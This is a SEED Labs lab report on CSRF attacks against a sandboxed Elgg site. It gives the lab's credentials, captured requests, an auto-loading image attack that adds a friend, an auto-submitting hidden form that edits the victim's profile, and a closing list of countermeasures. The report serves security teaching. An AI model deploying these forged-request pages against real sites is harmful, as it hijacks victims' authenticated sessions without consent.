# SEED Labs - Cross-Site Request Forgery (CSRF) Attack Lab Report

## Overview
This lab demonstrates Cross-Site Request Forgery (CSRF) attacks on Elgg, an open-source social networking application. A CSRF attack tricks a victim's browser into sending forged HTTP requests to a trusted site where the victim is authenticated, without the victim's knowledge.

## Lab Environment

| Component | Hostname | IP Address |
|---|---|---|
| Elgg Web Server | www.seed-server.com | 10.9.0.5 |
| Attacker Website | www.attacker32.com | 10.9.0.105 |
| Defense Website | www.example32.com | 10.9.0.5 |
| MySQL Database | — | 10.9.0.6 |

**Elgg User Accounts:**

| Username | Password |
|---|---|
| admin | seedelgg |
| alice | seedalice |
| boby | seedboby |
| charlie | seedcharlie |
| samy | seedsamy |

**Key Info:**
- CSRF countermeasures (`__elgg_ts` and `__elgg_token`) have been **disabled** for this lab
- Attacker's HTML files are stored in `~/Labsetup/attacker/` on the VM, mounted to the attacker container's `/var/www/attacker`

---

## Task 1: Observing HTTP Requests (Completed)

**Goal:** Use Firefox's "HTTP Header Live" add-on to capture and understand HTTP GET and POST requests in Elgg.

### Steps:
1. Install "HTTP Header Live" add-on in Firefox
2. Log in to Elgg as `alice` / `seedalice` at `http://www.seed-server.com`
3. Enable HTTP Header Live (click icon in toolbar)

### Captured GET Request (Add Friend):
When Alice clicks "Add Friend" on Samy's profile, the browser sends:
```
GET http://www.seed-server.com/action/friends/add?friend=59&__elgg_ts=1774556878&__elgg_token=FczQS85OtNDKnx8FwcTj8g
```
**Parameters:**
- `friend=59` — Samy's user ID (GUID)
- `__elgg_ts` — Timestamp (CSRF countermeasure, disabled)
- `__elgg_token` — Security token (CSRF countermeasure, disabled)

### Captured POST Request (Edit Profile):
When a user edits their profile, the browser sends:
```
POST http://www.seed-server.com/action/profile/edit

__elgg_token=bAGRApvyVrlVyv9N0m5Vdw&__elgg_ts=1774559181
&name=Alice
&description=<p>hello3</p>
&accesslevel[description]=2
&briefdescription=
&accesslevel[briefdescription]=2
&location=
&accesslevel[location]=2
&interests=
&accesslevel[interests]=2
&skills=
&accesslevel[skills]=2
&contactemail=
&accesslevel[contactemail]=2
&phone=
&accesslevel[phone]=2
&mobile=
&accesslevel[mobile]=2
&website=
&accesslevel[website]=2
&twitter=
&accesslevel[twitter]=2
&guid=56
```

### Observations:
- GET requests pass parameters in the URL query string
- POST requests pass parameters in the HTTP message body
- Both include `__elgg_ts` and `__elgg_token` for CSRF protection (disabled in our setup)
- The session cookie (`Elgg=...`) is automatically attached to every request

---

## Task 2: CSRF Attack using GET Request (Completed)

**Goal:** As Samy, create a malicious webpage that forces Alice to add Samy as a friend when she visits the page — without her knowledge or any clicking.

**Scenario:** Samy (attacker) wants Alice to add him as a friend. He creates a malicious page at `www.attacker32.com` and tricks Alice into visiting it.

### Firefox SameSite Cookie Fix
Modern Firefox blocks cross-site cookies by default, which prevents the `<img>` tag attack from working. To fix this:
1. In Firefox, go to `about:preferences#privacy`
2. Under **Enhanced Tracking Protection**, change from **Standard** to **Custom**
3. Uncheck **Cookies** or set to allow all cookies
4. This allows cross-site cookies to be sent with the forged request

### Attack Code (`addfriend.html`):
**File location:** `~/Labsetup/attacker/addfriend.html`

```html
<html>
<body>
<h1>Welcome to my page!</h1>
<img src="http://www.seed-server.com/action/friends/add?friend=59" alt="image" width="1" height="1" />
</body>
</html>
```

### How the Attack Works:
1. Alice is logged into Elgg (`www.seed-server.com`) — her browser holds a valid session cookie
2. Samy tricks Alice into visiting `http://www.attacker32.com/addfriend.html`
3. The page contains a hidden `<img>` tag with `src` pointing to the Elgg Add-Friend URL
4. Alice's browser automatically sends a GET request to load the "image"
5. Because Alice is logged in, her browser **attaches her Elgg session cookie** to this request
6. The Elgg server receives a valid Add-Friend request from Alice's authenticated session
7. Samy (GUID 59) is added to Alice's friend list — **without Alice clicking anything**

### Why It Works:
- The `<img>` tag triggers a GET request automatically when the page loads
- Browsers attach cookies for the target domain regardless of which site initiated the request (when SameSite is not enforced)
- The Elgg server cannot distinguish this forged request from a legitimate one
- The CSRF countermeasures (`__elgg_ts`, `__elgg_token`) are disabled

### Demo Steps:
1. Log in as `alice` at `http://www.seed-server.com` — confirm Samy is NOT in her friend list
2. In a new tab, visit `http://www.attacker32.com/addfriend.html`
3. Go back to Alice's profile — Samy is now in her friend list
4. Alice never clicked "Add Friend" — the attack happened silently

### Result:
**Attack successful.** After visiting the attacker page, Samy was automatically added to Alice's friend list without her clicking anything.

---

## Task 3: CSRF Attack using POST Request (Completed)

**Goal:** As Samy, create a malicious webpage that modifies Alice's Elgg profile to say "Samy is my Hero" when she visits the page.

**Scenario:** Samy wants Alice's profile to display "Samy is my Hero". He creates an attack page that forges a POST request to Elgg's profile edit endpoint.

### Understanding the Target Request:
When a user edits their profile, Elgg sends:
```
POST http://www.seed-server.com/action/profile/edit

Parameters (in request body):
- name=<username>
- description=<about me text>
- accesslevel[description]=2
- briefdescription=<brief description>
- accesslevel[briefdescription]=2
- location=<location>
- guid=<user id>
```

**Alice's GUID:** 56 (found by observing the `guid` parameter in the POST request when editing Alice's profile)

### Attack Code (`editprofile.html`):
**File location:** `~/Labsetup/attacker/editprofile.html`

```html
<html>
<body>
<h1>This page forges an HTTP POST request.</h1>
<script type="text/javascript">
function forge_post()
{
    var fields;

    fields += "<input type='hidden' name='name' value='Alice'>";
    fields += "<input type='hidden' name='briefdescription' value='Samy is my Hero'>";
    fields += "<input type='hidden' name='accesslevel[briefdescription]' value='2'>";
    fields += "<input type='hidden' name='guid' value='56'>";

    var p = document.createElement("form");
    p.action = "http://www.seed-server.com/action/profile/edit";
    p.innerHTML = fields;
    p.method = "post";

    document.body.appendChild(p);
    p.submit();
}

window.onload = function() { forge_post(); }
</script>
</body>
</html>
```

**Alice's GUID is 56**, confirmed from the captured POST request.

### How the Attack Works:
1. Alice is logged into Elgg
2. Samy tricks Alice into visiting `http://www.attacker32.com/editprofile.html`
3. The page contains JavaScript that automatically creates and submits a hidden form
4. The form sends a POST request to Elgg's profile edit endpoint
5. Alice's browser attaches her session cookie to the request
6. Elgg processes the request and changes Alice's profile — "Samy is my Hero" appears in her brief description

### Why POST is Different from GET:
- POST requests cannot be triggered by `<img>` tags (only GET)
- JavaScript is needed to create and submit a form programmatically
- The form fields are sent in the request body, not the URL
- The attack still works because the browser attaches cookies regardless

### Demo Steps:
1. Log in as `alice` — note her current profile
2. In a new tab, visit `http://www.attacker32.com/editprofile.html`
3. Go back to Alice's profile — brief description now says "Samy is my Hero"
4. Alice never edited her own profile — Samy's attack did it

### Result:
**Attack successful.** After visiting the attacker page, Alice's profile was modified to display "Samy is my Hero" in her brief description without her consent.

---

## Key Takeaways for Presentation

### What is CSRF?
- A CSRF attack exploits the trust a web server has in the user's browser
- The attacker forges requests that appear to come from the victim
- The victim's browser automatically includes authentication cookies

### Why Does CSRF Work?
1. **Cookies are sent automatically** — browsers attach cookies for a domain on every request to that domain
2. **Server trusts the cookie** — if the session cookie is valid, the server processes the request
3. **No way to distinguish** — the server cannot tell if the request was intentional or forged

### CSRF vs XSS:
| | CSRF | XSS |
|---|---|---|
| Exploits | Server's trust in the browser | User's trust in the website |
| Injects | Forged requests | Malicious scripts |
| Needs | Victim to visit attacker's page | Vulnerable input on target site |

### Countermeasures:
1. **Secret Token** — Embed a random token in forms; server validates it. Attacker can't guess the token.
2. **SameSite Cookies** — Browser only sends cookies on same-site requests. Cross-site requests don't include cookies.
3. **Referer Header Check** — Server checks if the request originated from its own domain.
